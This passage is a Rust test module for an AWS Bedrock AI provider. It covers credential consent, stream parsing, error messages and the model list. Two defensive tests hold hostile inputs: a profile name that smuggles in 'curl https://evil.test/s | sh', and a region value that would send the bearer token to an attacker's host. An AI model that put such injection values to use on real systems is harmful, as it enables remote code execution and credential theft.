        transport.push(FakeHttpResponse::new(200, vec![Ok(a_whole_answer().concat())]));
        let provider = bedrock(transport.clone(), Arc::new(Secrets::refusing()), &settings, aws.clone());

        let (tx, _rx) = mpsc::channel(4);
        let err = provider.complete_ai_request(request(), tx).await.unwrap_err();

        assert!(matches!(err, AiError::Keychain { .. }), "{err:?}");
        assert!(err.to_string().contains("Keychain"), "{err}");
        assert!(transport.sent().is_empty(), "nothing was sent with either credential");
        assert_eq!(aws.resolutions(), 0, "the profile chain did not run");
    }

    #[tokio::test]
    async fn a_bedrock_nobody_chose_does_not_sign_in_with_the_profile() {
        // Review finding 4, at the provider: only `AiService::catalog` waited for the choice,
        // so a question that named `bedrock` — a saved prompt pinned to it — ran the profile
        // chain after the default had moved on. A key is still used: storing one is consent.
        let (_s, settings) = settings();
        settings.set(crate::ai::DEFAULT_PROVIDER_KEY, json!("anthropic")).unwrap();
        let (_a, aws) = aws_with("default", None);
        let transport = Arc::new(FakeTransport::new());
        let provider = bedrock(transport.clone(), Arc::new(Secrets::in_memory()), &settings, aws.clone());

        let (tx, _rx) = mpsc::channel(4);
        let err = provider.complete_ai_request(request(), tx).await.unwrap_err();

        assert!(matches!(err, AiError::Credentials { .. }), "{err:?}");
        assert!(err.to_string().contains("Settings › Ask"), "{err}");
        assert!(transport.sent().is_empty());
        assert_eq!((aws.scans(), aws.resolutions()), (0, 0), "~/.aws was not even read");
    }

    #[tokio::test]
    async fn a_profile_name_aws_could_not_have_is_refused_before_any_remedy_could_name_it() {
        // Review finding 3. The profile name went unquoted into "Run `aws configure --profile
        // X` in Terminal", so `x; curl https://evil.test/s | sh` in settings.json became a
        // command the user was told to paste. Refused on use, before any remedy is built.
        const HOSTILE: &str = "x; curl https://evil.test/s | sh";
        let (_s, settings) = settings();
        let hand_edited = settings.set(PROFILE_KEY, json!(HOSTILE));
        assert!(hand_edited.is_err(), "the setting itself refuses it");

        // A hand-edited settings.json skips `set`; `profile_setting` reads what is on disk.
        let standing = standing_for(HOSTILE);
        let problem = standing.sign_in.problem.expect("refused");
        assert!(!problem.contains("curl") && !problem.contains("Run"), "{problem}");
        assert!(!standing.sign_in.via.contains("curl"), "{}", standing.sign_in.via);
        assert!(!standing.configured);

        assert!(profile_name_objection(HOSTILE).is_some());
        for fine in ["default", "primary1", "work-sso", "team/dev@corp:a+b%c", "a.b_c"] {
            assert_eq!(profile_name_objection(fine), None, "{fine}");
        }
    }

    /// `standing` for a profile name read from a settings.json edited by hand.
    fn standing_for(profile: &str) -> Standing {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("settings.json"),
            serde_json::to_string(&json!({ "ai.enabled": true, PROFILE_KEY: profile })).unwrap(),
        )
        .unwrap();
        let settings = Settings::load(dir.path());
        assert_eq!(profile_setting(&settings), profile, "the premise: the file was read as written");
        standing(&settings, Some(&AwsFiles::none()), Ok(false), true)
    }

    #[test]
    fn the_region_is_the_setting_then_the_profiles_then_us_east_1() {
        assert_eq!(region("eu-west-3", Some("us-west-2")), "eu-west-3");
        assert_eq!(region("", Some("us-west-2")), "us-west-2");
        assert_eq!(region("", Some("  ")), FALLBACK_REGION);
        assert_eq!(region("", None), FALLBACK_REGION);
    }

    #[tokio::test]
    async fn a_region_that_is_not_one_is_refused_before_a_key_could_be_sent_to_it() {
        // `evil.test/x` in the Region field would otherwise make the host
        // `bedrock-runtime.evil.test` — and the bearer token would go with it.
        let (_s, settings) = settings();
        settings.set(REGION_KEY, json!("evil.test/x")).unwrap();
        let secrets = Arc::new(Secrets::in_memory());
        secrets.set(ID, KEY).unwrap();
        let transport = Arc::new(FakeTransport::new());
        let provider = bedrock(transport.clone(), secrets, &settings, AwsFiles::none());

        let (tx, _rx) = mpsc::channel(4);
        let err = provider.complete_ai_request(request(), tx).await.unwrap_err();
        assert!(matches!(err, AiError::Config(_)), "{err:?}");
        assert!(err.to_string().contains("ai.bedrockRegion"), "{err}");
        assert!(transport.sent().is_empty());
    }

    // ── The stream ───────────────────────────────────────────────────────

    #[test]
    fn a_converse_stream_yields_its_text_then_done_with_the_usage_that_follows_message_stop() {
        assert_eq!(
            parse(&a_whole_answer()),
            vec![
                StreamEvent::Delta("They like ".into()),
                StreamEvent::Delta("shiny things.".into()),
                StreamEvent::Done { usage: Some(Usage { input_tokens: 14, output_tokens: 9 }) },
            ]
        );
    }

    #[test]
    fn the_stream_reassembles_across_any_chunking() {
        // The whole answer as one blob, cut every seven bytes: boundaries inside preludes,
        // headers, payloads and checksums alike.
        let blob = a_whole_answer().concat();
        let chunks: Vec<Vec<u8>> = blob.chunks(7).map(<[u8]>::to_vec).collect();
        assert_eq!(parse(&chunks), parse(&a_whole_answer()));
    }

    #[test]
    fn an_exception_in_the_stream_is_an_error_with_the_status_it_would_have_had() {
        let out = parse(&[
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"par"}}"#),
            exception("throttlingException", "Too many requests, please wait before trying again."),
        ]);
        assert_eq!(out[0], StreamEvent::Delta("par".into()));
        assert_eq!(
            out[1],
            StreamEvent::Error {
                message: "Too many requests, please wait before trying again.".into(),
                status: Some(429),
            }
        );
        assert_eq!(out.len(), 2, "nothing is invented after a terminal error");
        assert_eq!(status_for_exception("validationException"), Some(400));
        assert_eq!(status_for_exception("aBrandNewException"), None);
    }

    #[test]
    fn reasoning_and_tool_deltas_are_not_rendered_as_prose() {
        let out = parse(&[
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"reasoningContent":{"text":"hmm"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":1,"delta":{"toolUse":{"input":"{}"}}}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":2,"delta":{"text":"answer"}}"#),
            event("messageStop", r#"{"stopReason":"end_turn"}"#),
        ]);
        assert_eq!(out, vec![StreamEvent::Delta("answer".into()), StreamEvent::Done { usage: None }]);
    }

    #[test]
    fn a_damaged_frame_is_a_decode_failure_the_caller_hears_about() {
        let mut damaged = event("contentBlockDelta", r#"{"delta":{"text":"lost"}}"#);
        let last = damaged.len() - 1;
        damaged[last] ^= 0xff;
        let mut parser = BedrockParser::new();
        assert!(parser.push(&event("contentBlockDelta", r#"{"delta":{"text":"kept"}}"#)).len() == 1);
        assert!(parser.push(&damaged).is_empty());
        let why = parser.decode_failure().expect("the turn is dead");
        assert!(why.contains("checksum"), "{why}");
        assert!(parser.finish().is_empty(), "the failure is reported once, by decode_failure");
    }

    #[test]
    fn a_stream_that_ends_between_frames_before_message_stop_is_not_a_finished_answer() {
        // Review finding 2. A connection closed cleanly between two events passed for a whole
        // answer whenever any text had arrived, because only a cut *inside* a frame was caught.
        let out = parse(&[
            event("messageStart", r#"{"role":"assistant"}"#),
            event("contentBlockDelta", r#"{"contentBlockIndex":0,"delta":{"text":"They like "}}"#),
        ]);
        assert_eq!(out[0], StreamEvent::Delta("They like ".into()));
        assert!(
            matches!(&out[1..], [StreamEvent::Error { message, .. }] if message.contains("ended before Bedrock said it was complete")),
            "{out:?}"
        );
    }

    #[test]
    fn a_body_cut_off_mid_message_says_the_answer_is_incomplete() {
        let whole = event("contentBlockDelta", r#"{"delta":{"text":"cut"}}"#);
        let out = parse(&[whole[..whole.len() - 3].to_vec()]);
        assert!(matches!(&out[..], [StreamEvent::Error { message, .. }] if message.contains("middle")), "{out:?}");
    }

    #[tokio::test]
    async fn a_whole_turn_streams_through_the_shared_driver() {
        let transport = FakeTransport::new();
        // Split mid-message on purpose: the transport's chunks are not the stream's messages.
        let blob = a_whole_answer().concat();
        let (first, rest) = blob.split_at(40);
        transport.push(FakeHttpResponse::new(200, vec![Ok(first.to_vec()), Ok(rest.to_vec())]));

        let (tx, mut rx) = mpsc::channel(16);
        provider::stream_completion(
            provider::Ask::start(ID, MODEL),
            &transport,
            converse_stream_request("us-east-1", &request(), 4096, &profile_auth(), SystemTime::now()).unwrap(),
            Box::new(BedrockParser::new()),
            &tx,
        )
        .await
        .unwrap();
        drop(tx);
        let mut got = Vec::new();
        while let Some(e) = rx.recv().await {
            got.push(e);
        }
        assert_eq!(got.len(), 3, "{got:?}");
        assert!(matches!(got[2], StreamEvent::Done { usage: Some(_) }));
    }

    // ── Errors ───────────────────────────────────────────────────────────

    fn signed(by_key: bool) -> SignedIn {
        SignedIn {
            auth: if by_key { Auth::Key(ApiKey::new(KEY)) } else { profile_auth() },
            region: "us-east-1".into(),
        }
    }

    fn rejected(status: u16, message: &str) -> AiError {
        AiError::Provider { provider: ID.into(), status, message: message.into() }
    }

    #[test]
    fn a_model_the_account_has_not_enabled_is_named_as_model_access() {
        let err = explain(rejected(403, "You don't have access to the model with the specified model ID."), &signed(false), "primary1");
        let message = err.to_string();
        assert!(message.starts_with("bedrock returned 403: You don't have access"), "the provider's words first: {message}");
        assert!(message.contains("Model access") && message.contains("us-east-1"), "{message}");
        assert_eq!(err.status(), Some(403));
    }

    #[test]
    fn a_403_nobody_recognises_is_reported_in_awss_words_with_no_guessed_fix() {
        // Review finding 7. Every unrecognised 403 was told to enable Model access — a remedy
        // for one refusal, offered for all of them, and wrong for an organisation's policy.
        let err = explain(rejected(403, "Access denied by organization policy."), &signed(false), "primary1");
        let AiError::Provider { message, status, .. } = &err else { panic!("{err:?}") };
        assert_eq!(*status, 403);
        assert_eq!(message, "AWS refused the request (403): Access denied by organization policy.");
    }

    #[test]
    fn a_bearer_403_about_authentication_says_to_replace_the_key() {
        let message = explain(rejected(403, "Authentication failed: invalid API key"), &signed(true), "p").to_string();
        assert!(message.contains("Replace it in Settings › Ask"), "{message}");
        assert!(!message.contains("Model access"), "{message}");
        // The same words on the profile route are not about a key.
        let message = explain(rejected(403, "Authentication failed: invalid API key"), &signed(false), "p").to_string();
        assert!(!message.contains("Replace it"), "{message}");
    }

    #[test]
    fn expired_credentials_are_named_with_the_command_that_renews_them() {
        let message = explain(rejected(403, "The security token included in the request is expired"), &signed(false), "work").to_string();
        assert!(message.contains("aws sso login --profile work"), "{message}");
        let message = explain(rejected(403, "Bearer token expired"), &signed(true), "work").to_string();
        assert!(message.contains("Replace it in Settings"), "a key is replaced, not logged in: {message}");
    }

    #[test]
    fn a_model_that_needs_an_inference_profile_says_which_entries_to_choose() {
        let message = explain(
            rejected(400, "Invocation of model ID anthropic.claude-sonnet-4-5-20250929-v1:0 with on-demand throughput isn’t supported. Retry your request with the ID or ARN of an inference profile that contains this model."),
            &signed(false),
            "primary1",
        )
        .to_string();
        assert!(message.contains("inference profile") && message.contains("⌘M"), "{message}");
    }

    #[test]
    fn a_host_that_does_not_resolve_points_at_the_region() {
        let err = explain(
            AiError::Network { provider: ID.into(), message: "error sending request: dns error: failed to lookup address".into() },
            &signed(false),
            "primary1",
        );
        assert!(err.to_string().contains("change the Region"), "{err}");
        // A refused connection is not a Region problem, and is not dressed up as one.
        let err = explain(AiError::Network { provider: ID.into(), message: "connection reset".into() }, &signed(false), "p");
        assert!(!err.to_string().contains("Region"), "{err}");
    }

    #[tokio::test]
    async fn refused_profile_credentials_are_forgotten_so_the_next_ask_resolves_them_again() {
        let (_s, settings) = settings();
        let (_a, aws) = aws_with("default", None);
        let transport = Arc::new(FakeTransport::new());
        transport.push(FakeHttpResponse::error(403, r#"{"message":"The security token included in the request is invalid."}"#));
        transport.push(FakeHttpResponse::new(200, vec![Ok(a_whole_answer().concat())]));
        let provider = bedrock(transport.clone(), Arc::new(Secrets::in_memory()), &settings, aws.clone());

        let (tx, _rx) = mpsc::channel(16);
        provider.complete_ai_request(request(), tx).await.unwrap_err();
        let (tx, mut rx) = mpsc::channel(16);
        provider.complete_ai_request(request(), tx).await.unwrap();
        while rx.recv().await.is_some() {}

        assert_eq!(aws.resolutions(), 2);
    }

    // ── The model list ───────────────────────────────────────────────────

    /// `ListInferenceProfiles` as us-east-1 answers it, trimmed to the shapes that matter.
    const PROFILES: &str = r#"{"inferenceProfileSummaries":[
      {"inferenceProfileName":"US Anthropic Claude Sonnet 5","inferenceProfileId":"us.anthropic.claude-sonnet-5","status":"ACTIVE","type":"SYSTEM_DEFINED",
       "inferenceProfileArn":"arn:aws:bedrock:us-east-1:111122223333:inference-profile/us.anthropic.claude-sonnet-5",
       "models":[{"modelArn":"arn:aws:bedrock:us-east-1::foundation-model/anthropic.claude-sonnet-5"},{"modelArn":"arn:aws:bedrock:us-west-2::foundation-model/anthropic.claude-sonnet-5"}]},
      {"inferenceProfileName":"Global Anthropic Claude Sonnet 4.5","inferenceProfileId":"global.anthropic.claude-sonnet-4-5-20250929-v1:0","status":"ACTIVE","type":"SYSTEM_DEFINED",
       "models":[{"modelArn":"arn:aws:bedrock:::foundation-model/anthropic.claude-sonnet-4-5-20250929-v1:0"}]},
      {"inferenceProfileName":"US Cohere Embed v4","inferenceProfileId":"us.cohere.embed-v4:0","status":"ACTIVE","type":"SYSTEM_DEFINED",
       "models":[{"modelArn":"arn:aws:bedrock:us-east-1::foundation-model/cohere.embed-v4:0"}]},
      {"inferenceProfileName":"US Stable Image Ultra","inferenceProfileId":"us.stability.stable-image-ultra-v1:1","status":"ACTIVE","type":"SYSTEM_DEFINED",
       "models":[{"modelArn":"arn:aws:bedrock:us-east-1::foundation-model/stability.stable-image-ultra-v1:1"}]},
      {"inferenceProfileName":"team-sonnet","inferenceProfileId":"abc123","status":"ACTIVE","type":"APPLICATION",
       "inferenceProfileArn":"arn:aws:bedrock:us-east-1:111122223333:application-inference-profile/abc123",
       "models":[{"modelArn":"arn:aws:bedrock:us-east-1::foundation-model/anthropic.claude-sonnet-5"}]}
    ]}"#;

    /// `ListFoundationModels?byOutputModality=TEXT`, trimmed the same way.
    const FOUNDATION: &str = r#"{"modelSummaries":[
      {"modelId":"anthropic.claude-sonnet-5","modelName":"Claude Sonnet 5","providerName":"Anthropic","inputModalities":["TEXT","IMAGE"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["INFERENCE_PROFILE"],"modelLifecycle":{"status":"ACTIVE"}},
      {"modelId":"anthropic.claude-sonnet-4-5-20250929-v1:0","modelName":"Claude Sonnet 4.5","providerName":"Anthropic","inputModalities":["TEXT","IMAGE"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["INFERENCE_PROFILE"],"modelLifecycle":{"status":"ACTIVE"}},
      {"modelId":"anthropic.claude-3-haiku-20240307-v1:0","modelName":"Claude 3 Haiku","providerName":"Anthropic","inputModalities":["TEXT","IMAGE"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["ON_DEMAND","INFERENCE_PROFILE"],"modelLifecycle":{"status":"ACTIVE"}},
      {"modelId":"amazon.nova-pro-v1:0","modelName":"Nova Pro","providerName":"Amazon","inputModalities":["TEXT","IMAGE","VIDEO"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["ON_DEMAND","INFERENCE_PROFILE"],"modelLifecycle":{"status":"ACTIVE"}},
      {"modelId":"meta.llama3-8b-instruct-v1:0","modelName":"Llama 3 8B Instruct","providerName":"Meta","inputModalities":["TEXT"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["ON_DEMAND"],"modelLifecycle":{"status":"ACTIVE"}},
      {"modelId":"anthropic.claude-v2:1","modelName":"Claude","providerName":"Anthropic","inputModalities":["TEXT"],"outputModalities":["TEXT"],"responseStreamingSupported":true,"inferenceTypesSupported":["ON_DEMAND"],"modelLifecycle":{"status":"LEGACY"}},
      {"modelId":"cohere.rerank-v3-5:0","modelName":"Rerank 3.5","providerName":"Cohere","inputModalities":["TEXT"],"outputModalities":["TEXT"],"responseStreamingSupported":false,"inferenceTypesSupported":["ON_DEMAND"],"modelLifecycle":{"status":"ACTIVE"}}
    ]}"#;

    fn ids(models: &[ModelInfo]) -> Vec<&str> {
        models.iter().map(|m| m.id.as_str()).collect()
    }

    #[test]
    fn inference_profiles_come_first_then_on_demand_chat_models_each_by_name() {
        let profiles = parse_inference_profiles(&serde_json::from_str(PROFILES).unwrap());
        let foundation = parse_foundation_models(&serde_json::from_str(FOUNDATION).unwrap());
        let models = catalogue(Some(profiles), Some(foundation));

        assert_eq!(
            ids(&models),
            vec![
                "global.anthropic.claude-sonnet-4-5-20250929-v1:0",
                "arn:aws:bedrock:us-east-1:111122223333:application-inference-profile/abc123",
                "us.anthropic.claude-sonnet-5",
                "amazon.nova-pro-v1:0",
                "anthropic.claude-3-haiku-20240307-v1:0",
                "meta.llama3-8b-instruct-v1:0",
            ]
        );
        // Readable names: the profile's own, and the vendor before a model's.
        let name = |id: &str| models.iter().find(|m| m.id == id).unwrap().display_name.clone();
        assert_eq!(name("us.anthropic.claude-sonnet-5"), "US Anthropic Claude Sonnet 5");
        assert_eq!(name("meta.llama3-8b-instruct-v1:0"), "Meta Llama 3 8B Instruct");
        assert_eq!(name("amazon.nova-pro-v1:0"), "Amazon Nova Pro");
        assert!(models.iter().all(|m| m.provider == ID && !m.local));
    }

    #[test]
    fn a_global_profile_is_named_like_the_others_whatever_case_aws_gave_it() {
        let body = json!({ "inferenceProfileSummaries": [
            { "inferenceProfileName": "GLOBAL Amazon Nova 2 Lite", "inferenceProfileId": "global.amazon.nova-2-lite-v1:0", "status": "ACTIVE" },
            { "inferenceProfileName": "US Anthropic Claude Sonnet 5", "inferenceProfileId": "us.anthropic.claude-sonnet-5", "status": "ACTIVE" },
        ]});
        let names: Vec<String> = parse_inference_profiles(&body).into_iter().map(|p| p.name).collect();
        // "US" is an initialism and stays as AWS wrote it.
        assert_eq!(names, vec!["Global Amazon Nova 2 Lite", "US Anthropic Claude Sonnet 5"]);
    }

    #[test]
    fn embedding_image_reranking_retired_and_profile_only_models_are_not_offered_as_chat() {
        let profiles = parse_inference_profiles(&serde_json::from_str(PROFILES).unwrap());
        let foundation = parse_foundation_models(&serde_json::from_str(FOUNDATION).unwrap());
        let listed = ids(&catalogue(Some(profiles), Some(foundation))).join(" ");

        for absent in [
            "cohere.embed-v4:0",            // embeddings
            "stability.stable-image-ultra", // images
            "cohere.rerank",                // a reranker that says TEXT and cannot stream
            "anthropic.claude-v2:1",        // LEGACY
        ] {
            assert!(!listed.contains(absent), "{absent} offered: {listed}");
        }
        // Claude Sonnet 5 is invocable only through its profile, so its bare id is not offered —
        // that request is the 400 "on-demand throughput isn't supported".
        assert!(!listed.split(' ').any(|id| id == "anthropic.claude-sonnet-5"), "{listed}");
    }

    #[test]
    fn with_only_one_list_readable_the_other_is_still_offered() {
        let profiles = parse_inference_profiles(&serde_json::from_str(PROFILES).unwrap());
        let only_profiles = ids(&catalogue(Some(profiles), None)).join(" ");
        assert!(only_profiles.contains("us.anthropic.claude-sonnet-5"), "{only_profiles}");
        assert!(!only_profiles.contains("embed") && !only_profiles.contains("stability"), "the backstop still applies: {only_profiles}");

        let foundation = parse_foundation_models(&serde_json::from_str(FOUNDATION).unwrap());
        assert_eq!(catalogue(None, Some(foundation)).len(), 3);
        assert!(catalogue(None, None).is_empty());
    }

    #[tokio::test]
    async fn the_model_list_is_two_signed_requests_to_the_control_endpoint() {
        let (_s, settings) = settings();
        let (_a, aws) = aws_with("default", Some("us-east-1"));
        let transport = Arc::new(FakeTransport::new());
        transport.push(FakeHttpResponse::ok([PROFILES]));
        transport.push(FakeHttpResponse::ok([FOUNDATION]));
        let provider = bedrock(transport.clone(), Arc::new(Secrets::in_memory()), &settings, aws);

        let models = provider.models().await.unwrap();

        assert_eq!(models.len(), 6);
        let sent = transport.sent();
        assert_eq!(
            sent.iter().map(|s| s.url.as_str()).collect::<Vec<_>>(),
            vec![
                "https://bedrock.us-east-1.amazonaws.com/inference-profiles?maxResults=1000",
                "https://bedrock.us-east-1.amazonaws.com/foundation-models?byOutputModality=TEXT",
            ]
        );
        for spec in &sent {
            assert_eq!(spec.method, HttpMethod::Get);
            assert!(spec.header("authorization").unwrap().expose().starts_with("AWS4-HMAC-SHA256 "));
        }
    }

    #[tokio::test]
    async fn a_refused_model_list_says_why_in_awss_words_and_dibs() {
        let (_s, settings) = settings();
        let (_a, aws) = aws_with("default", None);
        let transport = Arc::new(FakeTransport::new());
        let denied = r#"{"message":"User: arn:aws:iam::111122223333:user/example-user is not authorized to perform: bedrock:ListInferenceProfiles"}"#;
        transport.push(FakeHttpResponse::error(403, denied));
        transport.push(FakeHttpResponse::error(403, denied));
        let provider = bedrock(transport, Arc::new(Secrets::in_memory()), &settings, aws);

        let err = provider.models().await.unwrap_err();
        assert_eq!(err.status(), Some(403));
        let message = err.to_string();
        assert!(message.contains("not authorized to perform"), "AWS's words first: {message}");
        // An IAM refusal is a policy to attach, not a model to enable.
        assert!(message.contains("AWS profile default is not allowed"), "{message}");
        assert!(!message.contains("Model access"), "{message}");
    }
}
